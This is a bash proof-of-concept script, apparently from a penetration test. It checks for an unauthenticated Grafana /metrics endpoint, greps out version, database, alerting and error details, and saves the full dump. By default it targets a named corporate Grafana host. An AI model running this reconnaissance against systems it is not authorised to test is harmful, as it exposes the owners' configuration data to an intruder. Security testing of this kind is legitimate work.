#!/bin/bash
# VULN-001: Unauthenticated Metrics Endpoint - Information Disclosure
# Grafana v12.1.0 - /metrics endpoint accessible without authentication
# Usage: ./metrics_disclosure.sh <grafana_url>

TARGET="${1:-https://grafana.svc.cps.t-systems.net}"

echo "=== Grafana Metrics Disclosure PoC ==="
echo "Target: $TARGET"
echo ""

echo "[*] Fetching unauthenticated metrics..."
RESPONSE=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/metrics")

if [ "$RESPONSE" == "200" ]; then
    echo "[!] VULNERABLE - /metrics accessible without authentication (HTTP $RESPONSE)"
    echo ""

    echo "[*] Extracting Go version..."
    curl -s "$TARGET/metrics" | grep "go_info" | head -3

    echo ""
    echo "[*] Extracting database info..."
    curl -s "$TARGET/metrics" | grep "grafana_database" | head -5

    echo ""
    echo "[*] Extracting alerting configuration..."
    curl -s "$TARGET/metrics" | grep "grafana_alerting" | head -10

    echo ""
    echo "[*] Extracting HTTP error rates..."
    curl -s "$TARGET/metrics" | grep 'status="500"' | head -5

    echo ""
    echo "[*] Extracting goroutine count..."
    curl -s "$TARGET/metrics" | grep "go_goroutines"

    echo ""
    echo "[*] Full metrics saved to metrics_dump.txt"
    curl -s "$TARGET/metrics" > metrics_dump.txt
else
    echo "[OK] Not vulnerable - /metrics returned HTTP $RESPONSE"
fi
